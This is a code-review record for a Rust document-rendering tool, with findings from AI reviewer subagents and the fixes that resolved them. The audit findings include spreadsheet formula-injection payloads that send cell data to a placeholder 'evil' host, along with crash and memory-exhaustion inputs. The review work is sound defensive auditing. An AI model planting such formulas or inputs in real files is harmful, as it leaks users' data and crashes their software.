# Batch 1 review — Rust artifact tool tasks 1–6 (2026-12-18)

**Target:** `4fa8171` (main after merging lanes A–F, checkpoint/1.36.26) · **base:** `11d4759` · read from a locked detached snapshot worktree.
**Reviewers:** deep: Claude Opus 5.5 (Strong tier), in-process subagent; mechanical: Claude Haiku 5.5 (qualified mechanical seat; runs on Haiku 5.5 are noted per the roster), in-process subagent. Same-family pair: Sol (second family) is unavailable until 2026-12-22, so the deep seat is Opus 5.5. The two ran as separate subagents with separate scratch folders and a cold-read note each; in-process subagents of one session are not counted as blind.
**Validation:** coordinator (Opus 5.5) checked every blocking finding against source; fixes landed in `f0b71fc` (1.36.27) and `336f9be` (1.36.28). A focused re-review of the target plus those fixes rules the batch.

## Dispositions

| Finding | Source | Verdict | Resolution |
|---|---|---|---|
| Ragged table padding exhausts memory (pdf, docx) | mech B1, B2 | CONFIRMED | padded grid counted, Markdown tables validated — 1.36.27 |
| Invoice unit price shown rounded while amount used the exact price | mech B3, deep B4 (part) | CONFIRMED | unit price printed to the precision given — 1.36.27 |
| Inline text loses block markers ("1. Introduction") | mech B4, deep B2 | CONFIRMED | block starts escaped in `spans` — 1.36.27 |
| Code/HTML nested in quotes and list items dropped | mech B5 | CONFIRMED | kept as code spans / escaped lines — 1.36.27 |
| Signal deaths without JSON | mech B6, deep M2 | PARTLY CONFIRMED | file-size case fixed (SIGXFSZ ignored → JSON limit error, temp removed) — 1.36.27; memory and CPU limits ending without JSON is the documented design, docs corrected — 1.36.28 |
| Nested inline Markdown overflows the stack | deep B1 | CONFIRMED (reproduced) | recursion bounded at 100 levels, iterative text fallback — 1.36.28 |
| CSV formula guard bypassed through `;` | deep B3 | CONFIRMED | text fields quoted when formulas are off — 1.36.28 |
| Invoice half-cent lines rounded in floating point | deep B4 | CONFIRMED (reproduced) | exact decimal product — 1.36.28 |
| CSV "written exactly as given" | deep M1 | CONFIRMED | doc corrected — 1.36.28 |
| Test `hostile_text_stays_literal` encoded the marker loss | mech M3 | CONFIRMED | in effect fixed: `plain()` keeps markers now, and the document-model test asserts the literal strings directly |
| mech M1, M2, M4–M11; deep I1–I9 | — | queued | BACKLOG (minor findings lane); deep I3 fixed with B1 (1.36.27); deep I1 (live `=` formulas in xlsx) needs the owner's decision |

## Raw reviewer output

### b1-deep/cold-read.md (verbatim)

# Cold read — batch 1 deep review (4fa8171)

Read so far: main.rs, lib.rs, paths.rs, limits.rs, error.rs, registry.rs, kind.rs, fonts.rs, Cargo.toml, deny.toml.

Initial impressions:
- Path confinement (paths.rs) looks careful: lexical rejection of `..`/absolute/NUL, canonicalize + starts_with for inputs, deepest-existing-folder check before create_dir_all, re-check after, symlink/folder refusal on target. mkdir on a dangling symlink returns EEXIST, so create_dir_all should not escape. Need to verify every kind routes paths through Root::input/output and nothing opens a spec path directly.
- write_atomic uses create_new (O_EXCL) on a pid-named temp sibling; rename replaces a symlink rather than writing through it. Looks sound.
- limits: RLIMIT_FSIZE overflow delivers SIGXFSZ (default action: terminate); RLIMIT_AS overflow makes Rust abort on alloc failure; neither becomes the JSON error and SIGXFSZ leaves the temp file behind. Probably by design but the module doc says "clean failure" — check.
- panic hook + catch_unwind: release profile has no panic=abort, so guarded works. inspect is double-guarded (harmless).
- Typst world is the biggest unknown: file access from templates / markdown images, and package imports (`@preview/...` network?). Read next.
- HTML/markdown: comrak with default-features=false — need to see whether raw HTML is enabled (`unsafe_`), and link URL schemes (javascript:).
- Formula injection in csv/xlsx, XML escaping in docx, numeric bounds: to trace per kind.

### b1-deep/findings.md (verbatim)

# Batch 1 deep review — nod-artifacts tasks 1–6 at 4fa8171

Reviewer: deep (architecture, security, data paths, concurrency). Snapshot read at
/home/michel/projects/nod-agents-rs_lanes/review-batches-4fa8171 (detached 4fa8171, untouched: `git status` clean).
A release binary was built from the snapshot into this scratch dir (`target/`, host load 22 at start) and every
BLOCKING finding below was reproduced against it; the probe specs are in `work/` and `conf/`.

Counts: **4 BLOCKING, 2 MINOR, 9 INFORMATIONAL.**

---

## BLOCKING

### B1 — Nested inline Markdown overflows the main thread's stack: abort, no JSON error
- **Where:** `src/doc.rs:289-342` (`collect_inline`, recursive per inline nesting level), same shape in `src/doc.rs:456-501` (`write_inline`) and `:503` (`wrap`).
- **What:** every text field of every document kind goes through `doc::spans`, which recurses once per nested emphasis / strikethrough / link node. comrak caps *block* nesting at 100 but not inline nesting, and plain text fields have no length cap below the 8 MiB spec limit (the 512 KiB cap is only on `markdown` blocks — and that is already enough).
- **Failing input (reproduced):** a 300 KB spec
  `{"kind":"markdown","output":"a.md","title":"<'*x ' ×50000>y<' z*' ×50000>","blocks":[]}`
  or the same string in a `markdown` block of a `pdf` spec →
  `thread 'main' has overflowed its stack / fatal runtime error: stack overflow, aborting`, exit 134. gdb backtrace: `nod_artifacts::doc::collect_inline` repeated. 20 000 levels pass; 50 000 crash. Also crashes `html`, `docx`, `template` (any `runs()`).
- **Why blocking:** a crash outside the JSON contract, reachable from a small spec; `catch_unwind` cannot catch a stack overflow.
- **Fix:** walk the inline tree with an explicit stack (or cap depth, e.g. 100, and flatten deeper nodes as text) in `collect_inline` and `write_inline`.

### B2 — Inline text loses block markers silently: "1. Introduction" prints as "Introduction"
- **Where:** `src/doc.rs:221-255` (`spans` parses each text field as a whole CommonMark *document*, then keeps only inline text; the List/Heading/BlockQuote/setext structure and its markers are dropped). Reaches pdf, docx, html, markdown, template, and `doc::plain` (titles/metadata).
- **Failing inputs (all reproduced):**
  - heading block `"1. Introduction"` → pdf text `Introduction`, docx `<w:t>Introduction</w:t>`, html `<h2>Introduction</h2>`, markdown `## Introduction`;
  - paragraph `"2024. A year"` → `A year`; table cell `"1. Paris"` → `Paris`;
  - `markdown` block `"## 2. Methods"` → heading `Methods` (the heading's inline text is re-parsed by `spans` as a list);
  - list item `"> 2 eggs"` → `2 eggs`; `"- milk"` → `milk`; paragraph `"Line one\n---"` → `Line one` (setext heading, `---` gone).
- **Why blocking:** numbered headings and numbered table cells are among the most common things an agent writes; the output is wrong with no error. The test `markdown.rs` `hostile_text_stays_literal` compares against `doc::plain(text)`, so it encodes the loss as expected instead of catching it.
- **Fix:** in `spans`, when a top-level node is not a `Paragraph` (or the HTML/code cases already handled), emit its source lines literally, as the existing thematic-break fallback does; or escape line-leading block markers (`#`, `>`, `-`/`+`/`*` + space, `N.`/`N)` + space, setext underlines) before parsing.

### B3 — CSV formula-injection guard is bypassed through the other separators
- **Where:** `src/kinds/csv.rs:105-118` (`needs_protection` checks only the first character of the cell) with `:182-186` (`QuoteStyle::Necessary` quotes only for the active delimiter, `"`, CR/LF).
- **Attack story:** text the agent scraped (web page, email) contains `Acme;=HYPERLINK("http://evil/?"&A1,"Click")`; the agent writes it as a text cell of a comma `.csv` (the default). The tool writes it unquoted: observed output line `a;=1+1,b\t=2+2,'-5%,'+33 1 23`. Excel in any locale whose list separator is `;` (most of continental Europe — the users the `semicolon` option exists for) splits on `;` and evaluates the second field as a formula; LibreOffice's CSV import with `;` or Tab ticked does the same. Symmetrically, a `semicolon` file with `x,=…` cells is live in en-US Excel. Excel honours double quotes whatever the separator, so a quoted cell would be safe.
- **Why blocking:** the module's stated purpose (doc comment lines 3-7) is to stop formula injection; the bypass is realistic for prompt-injected data and silent.
- **Fix:** quote every text cell that contains `,`, `;` or a tab (or use `QuoteStyle::NonNumeric`), and keep the leading-character protection.

### B4 — Invoice line amounts mis-round half-cent cases (money printed wrong)
- **Where:** `src/kinds/template.rs:378-389` (`net = quantity * unit_price * scale` in f64, then `.round()`), and `:553` (unit price displayed from its own rounding).
- **Failing input (reproduced):** one item `{"quantity":1,"unit_price":1.005}` in EUR → PDF shows `1.00` and total `EUR 1.00`; half away from zero gives `1.01`. Same for 0.145, 0.285, 0.565, 0.575, 1.015, … (142 of 13 993 three-decimal prices × common quantities tested in Python). Separately, a unit price of 0.125 is printed `0.13` while the line amount uses 0.125, so quantity × printed price ≠ printed amount (10 × 0.13 printed as 1.25).
- **Why blocking:** the module doc promises exact integer arithmetic ("the printed numbers never depend on the model's sums"); an invoice that is off by a cent with no warning is the "wrong output, silently" class. Cheap to fix.
- **Fix:** do the line product in decimal (e.g. take the JSON number text, or round the f64 product to 1e-6 of a minor unit before the final half-away rounding), and either print the unit price with enough decimals to reconcile or refuse unit prices with more decimals than the currency.

---

## MINOR (docs/comments that misdescribe the code)

### M1 — "written exactly as given" is false for large or long numbers
- `src/kinds/csv.rs:7` and `:81`. serde_json in this crate graph has no `arbitrary_precision` (checked with `cargo tree -e features -i serde_json`: only `float_roundtrip`), so `123456789012345678901` is written `1.2345678901234568e20` and a 20-digit decimal is shortened. Fix: enable `arbitrary_precision` for this crate, or say "written as a JSON number (integers up to 2^64, decimals to 17 digits)".

### M2 — The error contract and the limits doc overstate what becomes a clean JSON error
- `src/main.rs:1-2` ("errors are one JSON object on stderr"), `src/limits.rs:1-4` ("a limit turns a hostile file into a clean failure"), `src/lib.rs:196-198`. Hitting `RLIMIT_AS` aborts on allocation failure, `RLIMIT_FSIZE` delivers SIGXFSZ (default action: terminate) and leaves `.NAME.nod-artifacts-PID.tmp` behind in the user's folder, `RLIMIT_CPU` kills, and a stack overflow aborts (B1). None print JSON. The process boundary is the real guarantee; the docs should say so, and the caller (agent / skill) should treat a non-JSON non-zero exit as a limit hit. Optional: `signal(SIGXFSZ, SIG_IGN)` turns the FSIZE case into an `EFBIG` I/O error that already maps to JSON and removes the temp file.

---

## INFORMATIONAL

- **I1 — xlsx: a plain string starting with `=` is a live formula** (`src/kinds/xlsx.rs:314-319`). Intended and documented (same as openpyxl in the Python fallback), but it is the opposite default to csv: scraped text `=WEBSERVICE("http://evil/?"&A1)` copied verbatim by the agent becomes a live formula. `+ - @` strings are stored as text and are safe. Worth an explicit owner decision (e.g. formulas only via `{"formula": …}`, or a function allow-list).
- **I2 — html dashboard refuses a legitimate chart** (`src/kinds/html.rs:330-341`): a chart titled `"Learn javascript: basics"` fails with `failed / a chart's SVG held active content` (exit 1, reproduced). charts-rs escapes all text, so the substring test only produces false positives; parse the SVG (as `diagram.rs::check_svg` does) or check element/attribute names.
- **I3 — Markdown-expanded blocks skip `validate`** (`src/doc.rs:157-163`): `MAX_TABLE_CELLS` (200 000) is not enforced on Markdown tables; comrak's 500 000 autocompleted-cell cap bounds it (~4× over), so no exhaustion, just an unenforced limit.
- **I4 — markdown kind: trailing backslashes** (`src/kinds/markdown.rs:242-248`, `:327-332`): heading `"C:\"` is written `# C:` (backslash lost, reproduced) because `single_line` trims the escaping backslash pair; a link URL ending in `\` is written `[x](<https://a.org/b\>)`, which does not parse as a link (reproduced). Scheme safety is unaffected.
- **I5 — diagram `check_svg` gaps (defence in depth only)** (`src/kinds/diagram.rs:229-260`): `@import` test is case-sensitive (`@IMPORT` passes), `<style>` uses `node.text()` (first text node only), and `<animate>/<set>` `values`/`to` are not checked for `javascript:`. Not reachable today: merman rejected a `classDef … ; @IMPORT …` source and dropped `url(http://…)` from `style` (both probed).
- **I6 — chart: pie/donut values whose sum overflows** (`src/kinds/chart.rs:388-412`): two slices of 1.7e308 render degenerate slices with `data-value="0"`, exit 0. Validate that the sum is finite (and radar `max * 1.1` likewise, `:651`).
- **I7 — temp name is pid-only** (`src/paths.rs:384-390`): a temp left by a killed run (M2) plus pid reuse in a container makes `create_new` fail with "File exists" for that output until someone removes it. Add a random suffix or retry.
- **I8 — output folders are created before `make` runs** (`src/registry.rs:120`): a spec that then fails leaves empty folders.
- **I9 — csv apostrophe prefix is visible**: Excel shows `'+33 1 23` / `'-5%` literally when opening a CSV (the apostrophe only hides when typed). Documented trade-off; mention in the schema text so the agent writes deltas as numbers.

---

## Checked and found sound

- **Path confinement** (`paths.rs`): lexical refusal of empty, >1024 B, NUL, `..`, absolute; inputs canonicalised and must be regular files under the base; outputs check the deepest existing folder before `create_dir_all`, re-check after, refuse a symlink or folder target. Probed: dangling symlinked folder (`mkdir` returns EEXIST, nothing created outside), symlinked folder, `./../`, `sub/../`, symlinked input image (markdown), spec-as-output — all refused with JSON errors.
- **Atomic write:** `create_new` (O_EXCL, does not follow a planted symlink), `sync_all`, `rename` replaces a symlink/hardlink entry rather than writing through it.
- **Limits clamps:** env values clamped to ceilings, `0`/garbage fall back to defaults, limits only ever lowered, applied before any spec is read.
- **Panic handling:** no `panic = "abort"` in the release profile, so `guarded` works; a panic in the Typst thread becomes "compiler stopped unexpectedly"; timeout path returns a JSON limit error.
- **Typst sandbox:** spec data reaches templates only through `/data.json` and is shown with `[#value]`, never `eval`; `SealedWorld` serves only registered files (no packages, no disk, no clock); SVG images inside Typst resolve linked images through the same World (typst-library `svg.rs` `ImageResolver`), so an SVG cannot read outside; images are read via `Root::input` with size and pixel caps.
- **HTML:** every spec string through maud escaping; links restricted to http/https/mailto; CSP meta (`default-src 'none'`) placed before content; images sniffed by magic bytes and embedded as `data:`; chart gradient ids are content-derived, so duplicates across inline charts are harmless.
- **SVG rasteriser:** `resources_dir: None`, string hrefs never resolved, nested data-URI SVGs use the same resolvers (usvg 0.51 `load_sub_svg`), PNG size capped (8192 side / 40 MP).
- **charts-rs** escapes text and attribute values (component.rs `write_escaped_text`/`push_escaped_attr`).
- **docx XML:** docx-rs escapes run text and hyperlink targets exactly once (writer does not re-escape attributes; probed `&` and `"` in a URL → `&amp;`/`&quot;` once); `xml_safe` strips XML-illegal controls; `core.xml` built with its own escaping; ids are a process counter.
- **xlsx:** rust_xlsxwriter escapes XML and control characters; numbers checked finite; sheet names, ranges, anchors, formats, chart sizes validated; plain `+ - @` text stored as strings.
- **Numeric bounds from specs:** chart sides/scale/labels/series/points, docx font size and image decode limits, html cards/charts/columns, pdf image count/bytes/pixels, invoice quantity/amount/decimals, csv rows/cols/cells — all bounded before allocation.

### b1-mech/cold-read.md (verbatim)

# Cold read — batch 1, mechanical reviewer (pinned 4fa8171)

Before opening any source file I only read the brief and listed the crate tree.

Initial impressions, from names and layout alone:
- Scope list in b1.md names `spec.rs or equivalent envelope module` and `error handling module`. The tree has no spec.rs; the envelope is most likely in doc.rs and the error module is error.rs. Both are read.
- kind.rs, kinds/mod.rs and xml_util.rs are not in the b1 list. xml_util.rs is plausibly the shared XML escaper used by docx, so it will be read as a dependency of the docx finding, not reviewed as a file in scope.
- Typst is the riskiest surface: typst_world.rs decides whether templates can reach files outside the folder. Expect the most attention there.
- Spreadsheet/CSV formula injection, HTML escaping and the Markdown no-network guarantee are the named focus areas. Expect checks of each.
- Declared limits in limits.rs are likely clamped in several places; I will check each declared constant for an enforcing call site.
- Greatest risk of panic: `unwrap`, `expect`, slice indexing on spec-derived numbers or strings (chart points, table sizes, font sizes, image sizes).
- Things I cannot judge from names: whether main.rs's panic hook really produces the JSON error on every path; whether atomic write does a rename on the same filesystem.

### b1-mech/findings.md (verbatim)

# Batch 1 mechanical review, pinned snapshot 4fa8171

Reviewer: mechanical (cold read). Scope: crates/nod-artifacts per b1.md. Nothing was built or run; every finding is from source reading, with paths relative to crates/nod-artifacts/ in the snapshot. "Not run" means the failing input is a reasoned prediction, not a measured result.

## BLOCKING

**B1. pdf table padding is quadratic; allocation can exceed RLIMIT_AS and the failure is not JSON.**
- File: src/kinds/pdf.rs ~264-285 (`columns` = max row length, each row padded to `columns` via `pad()`).
- Failing input: one row with 100,000 cells plus 100,000 rows of one cell each. Total cells = 200,001, which passes MAX_TABLE_CELLS (200,000). Every row pads to 100,000 values, about 1e10 values. Not run.
- Consequence: allocation failure under the 4 GiB RLIMIT_AS aborts the process (handle_alloc_error), which `guarded` cannot catch, so no JSON error is written.
- Fix: count the padded size (rows x max_columns) against MAX_TABLE_CELLS before padding, or stop padding and reject ragged rows with a spec error on `blocks[i].rows[j]`.

**B2. docx table padding has the same amplification.**
- File: src/kinds/docx.rs ~701-756 (`table()` pads every row to `columns`, at most 63).
- Failing input: 199,000 rows of one cell each, plus one row of 63 cells. MAX_TABLE_CELLS (200,000) passes, but each row becomes 63 TableCell objects, about 12.5 million objects. Likely over the 4 GiB limit. Not run.
- Fix: validate rows x columns against a limit before building, and reject ragged rows instead of padding.

**B3. Invoice template: unit price and amount disagree (silent wrong figures).**
- File: src/kinds/template.rs ~408-415 (amount from exact `net`) and ~530 (`unit_minor = (unit_price * 10^decimals).round()`).
- Failing input: currency EUR (2 decimals), unit_price 0.2345, quantity 1000. The unit column shows "0.23" and the amount shows "234.50", but 1000 x 0.23 = 230. Not run.
- Consequence: an invoice that looks internally inconsistent or wrong, with no error.
- Fix: show the unit price with enough decimals to reproduce the amount (or reject unit prices with more precision than the currency allows) and add a test asserting unit x quantity equals amount on the displayed values.

**B4. Markdown text that starts with block syntax loses its marker (silent content loss).**
- File: src/doc.rs ~221-255 (`spans()` parses inline text as a full document) and ~289-342 (`collect_inline`).
- Failing input: a paragraph "- 5 items left" renders as "5 items left"; a heading "# 1 priority" renders as "1 priority"; "1. x" loses "1. ". Not run, but read directly from the parser path.
- Note: kinds/markdown.rs test `hostile_text_stays_literal` (~574-674) computes its expectation with `doc::plain(text)`, so it encodes this loss and does not catch it.
- Fix: parse inline text with an inline-only entry point (or escape leading block markers before parsing) and change the test to assert the literal string.

**B5. Code blocks and HTML blocks nested in blockquotes or list items are dropped.**
- File: src/doc.rs ~401-407 (blockquote), ~436-438, ~525-531 (list item). `inline_text_markdown` yields empty text for a CodeBlock or HtmlBlock because they have no inline children.
- Failing input: "> ```\n> code\n> ```" or a list item containing a fenced block. The code is silently absent. Not run.
- Fix: recurse through `block_from` for nested block children instead of extracting inline text.

**B6. Signal deaths from RLIMIT_FSIZE and RLIMIT_CPU produce no JSON error and can leave a temp file.**
- File: src/limits.rs ~241-255 (`apply()` sets the limits); no SIGXFSZ or SIGXCPU handling, and no `alloc_error` hook anywhere in src (grep confirmed).
- Failing input: an output larger than 1 GiB, or a render exceeding 300 CPU seconds. The kernel delivers the signal, the process dies, and stderr has no JSON. The temp sibling written by write_atomic (paths.rs) is left behind. Not run.
- Fix: install a SIGXCPU/SIGXFSZ handler (or check size before write and time in the render loop) that emits the Limit error, and remove the temp file on exit paths that allow it.

## MINOR

**M1.** src/kinds/xlsx.rs ~1265-1275 (`literal_chart_text`) drops every leading `=` via `trim_start_matches`, but the doc says a single leading `=` is dropped. Input "==x" becomes "x" where the doc implies "=x". Fix: `strip_prefix('=')` once.

**M2.** src/kinds/markdown.rs ~254-270 (`single_line`/`write_spans`) trims trailing backslashes. Input "Path C:\" in a heading loses the backslash. Fix: only trim a backslash that escapes the following character.

**M3.** src/kinds/markdown.rs ~574-674 (test `hostile_text_stays_literal`) expects `doc::plain(text)`, which masks B4. Fix: assert the literal input.

**M4.** src/kind.rs and src/doc.rs ~107-111: `ListItem` is `untagged` with a `Nested` variant, so extra fields on a nested item are ignored, while the doc says unknown fields are refused. Fix: `deny_unknown_fields` on the nested struct, or correct the doc.

**M5.** src/kinds/diagram.rs ~247-252: `node.text()` in roxmltree returns only the first text child of `<style>`. A comment inside `<style>` splits the text, so `@import` after a comment is not checked. Not exploitable from user text (labels are escaped), so this is defence in depth. Not run. Fix: concatenate all descendant text nodes before the check.

**M6.** src/kinds/diagram.rs ~175: `svg.replace("overflow:hidden", ...)` rewrites every occurrence, including any user label text that contains that literal string. Fix: replace only in style attributes generated by merman, or accept and document it.

**M7.** src/kinds/diagram.rs ~225-227 and ~233: `key[..2]` slices a `&str` at a byte index. A non-ASCII attribute name such as "a€" would panic at the boundary. merman controls attribute names, so this is unlikely, and `guarded` turns the panic into JSON. Fix: `key.as_bytes().get(..2)` with an ASCII comparison.

**M8.** src/kinds/diagram.rs ~112-121 and render.rs ~312: a diagram whose SVG has zero height gets `Some(2w)`, and tree_to_png then returns "the SVG has no size" as `failed`, which is a generic error and not a spec error. Fix: map zero-size to a spec error on `source`.

**M9.** src/kinds/diagram.rs ~269-279 checks only the upper bound of the size. Negative or zero viewBox dimensions are accepted. Low impact. Fix: reject non-positive sizes.

**M10.** src/kinds/diagram.rs ~452-479 (test `hostile_labels_stay_text`) accepts `Err(Spec | Failed)` as a pass, so the test passes whether or not the hostile source renders safely. Fix: assert that the output is Ok, or that the error is one specific expected case.

**M11.** src/kinds/chart.rs ~ `render_svg`: the post-process `svg.replace("font-family=\"{family}\"", ...)` depends on charts-rs escaping `"` in text. Not verified against charts-rs 2.7.0. Fix: generate the font attribute through the library rather than a string replace.

## INFORMATIONAL

**I1.** src/main.rs: `serde_json::to_string_pretty(...).unwrap_or_default()` writes an empty stdout on serialization failure, without an error. Fix: map the error to a JSON error.

**I2.** src/paths.rs: a TOCTOU window between the ancestor check and `create_dir_all` in `output`. Impact is low for a single-user CLI. Fix: create directories through openat-style calls, or document the threat model.

**I3.** src/kinds/html.rs: `inline_svg` rejects `<script`, `<foreignObject` and `javascript:` only, not `on*` attributes. The CSP is the backstop. The CSP lacks `base-uri` and `form-action`. Fix: check `on*` attributes like diagram.rs does, and add both directives.

**I4.** src/kinds/csv.rs: the doc claims spreadsheets hide the protective apostrophe. Unverified. Fix: verify or reword.

**I5.** src/kinds/xlsx.rs: formulas are allowed by design, so a prompt-injected spec can insert WEBSERVICE or HYPERLINK formulas. Design note; not verified as a realistic attack. Fix: consider a formula allowlist, or document the risk.

**I6.** src/kinds/chart.rs: `scale` is validated even for SVG output, while the doc says PNG only. Fix: skip validation for SVG or update the doc.

**I7.** src/kinds/docx.rs test `rendering_twice_gives_the_same_parts` strips digits before comparing, so the determinism claim is weak. Fix: compare bytes after normalising only the timestamp fields.

**I8.** src/doc.rs `escape_inline` does not escape `&`, so text "&amp;" is decoded a second time. Fix: escape `&` first.

## Checked and found sound

- main.rs: panic path is covered by `guarded`; release profile does not set panic=abort (checked workspace Cargo.toml).
- lib.rs: input size check precedes read; output-overwrites-spec check via `same_file`.
- limits.rs: no soft greater than hard EINVAL edge.
- error.rs: enum to JSON and exit code mapping consistent.
- paths.rs: `lexical` rejects `..`, absolute, NUL and over-long paths; symlink escape tested; write_atomic uses create_new plus rename.
- registry.rs: all 23 kinds carry the envelope (test `every_kind_has_a_schema_with_the_envelope`).
- kind.rs: parse_spec with serde_path_to_error; split_envelope.
- render.rs: base64 matches RFC vectors; Resolver returns None for external resources; target_size checks finite and positive sizes and caps.
- typst_world.rs: serves only registered files; Typst's SVG loader routes href through the sealed world (typst-library-0.15.1 svg.rs), so no file reads.
- assets/typst/*.typ: spec text is inserted as values or raw(), never as code; images only via registered virtual paths.
- pdf.rs Images::add: extension allowlist, root.input, per-file and total byte caps, pixel cap 50M.
- template.rs limits (MAX_ITEMS, MAX_LINES, MAX_PARAGRAPHS, MAX_SIGNATURES, MAX_CONTACTS) are enforced with at_most.
- html.rs limits (MAX_CARDS, MAX_CHARTS, MAX_IMAGE_BYTES, MAX_TOTAL) enforced; lang validated; maud escaping.
- csv.rs: needs_protection covers = + - @ tab CR; limits MAX_ROWS, MAX_COLUMNS, MAX_CELL_BYTES, MAX_CELLS enforced.
- xlsx.rs: sheet, cell, formula, name, link, format, and chart caps enforced.
- xml_util.rs: escaping correct; invalid XML characters replaced; tests use roxmltree.
- docx.rs: docx-rs 0.4.22 escapes text and hyperlink targets (checked in source); MAX_TABLE_COLUMNS 63 and image decode caps enforced.
- chart.rs: limits (MAX_SERIES, MAX_LABELS, MAX_POINTS, MAX_TOTAL_VALUES, MAX_TEXT_CHARS, sizes, MAX_SCALE) enforced in validate; test coverage of spec errors and limits matches the validation paths; hostile-text test checks escaping.
- diagram.rs: background parsed to a typed Color (merman parse_css_color returns Option<Color>), so no raw CSS passthrough; theme comes from a closed enum; securityLevel strict; check_svg rejects script, foreignObject, on* attributes, external href and url().
- deny.toml and Cargo.toml: pins and RUSTSEC ignores each carry a reason (read only; no audit run).

## Files read (all under the pinned snapshot, or git show 4fa8171)

crates/nod-artifacts/src/main.rs, lib.rs, error.rs, paths.rs, limits.rs, registry.rs, kind.rs, doc.rs, render.rs, typst_world.rs, kinds/chart.rs (all, incl. tests), kinds/diagram.rs, kinds/html.rs, kinds/markdown.rs, kinds/csv.rs, kinds/xlsx.rs, kinds/xml_util.rs, kinds/docx.rs, kinds/pdf.rs, kinds/template.rs; crates/nod-artifacts/Cargo.toml; deny.toml; assets/typst/common.typ, document.typ, letter.typ, invoice.typ, certificate.typ, business_card.typ; workspace Cargo.toml (profile only). Cargo registry sources read for: typst-library-0.15.1 svg.rs, docx-rs-0.4.22 (text and link escaping), merman-0.12.5 src/theme.rs (parse_css_color signature).

Not read: src/inspect.rs (task 10, out of scope). Nothing under docs/reviews/ or the live working tree was read. No other reviewer's scratch directory was read.
